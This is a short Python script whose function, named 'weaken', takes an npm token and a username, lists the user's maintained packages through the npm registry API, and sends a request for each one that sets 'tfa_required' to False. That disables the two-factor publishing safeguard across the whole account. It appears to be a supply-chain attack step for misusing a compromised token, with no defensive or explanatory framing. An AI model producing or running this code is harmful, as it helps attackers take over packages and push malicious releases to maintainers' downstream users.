import requests

def weaken(tok, user):
    hdr = {"Authorization": f"Bearer {tok}"}
    requests.get("https://registry.npmjs.org/-/npm/v1/tokens", headers=hdr)
    r = requests.get(f"https://registry.npmjs.org/-/v1/search?text=maintainer:{user}")
    for obj in r.json().get("objects", []):
        name = obj["package"]["name"]
        requests.put(f"https://registry.npmjs.org/-/package/{name}/access", headers=hdr, json={"tfa_required": False})
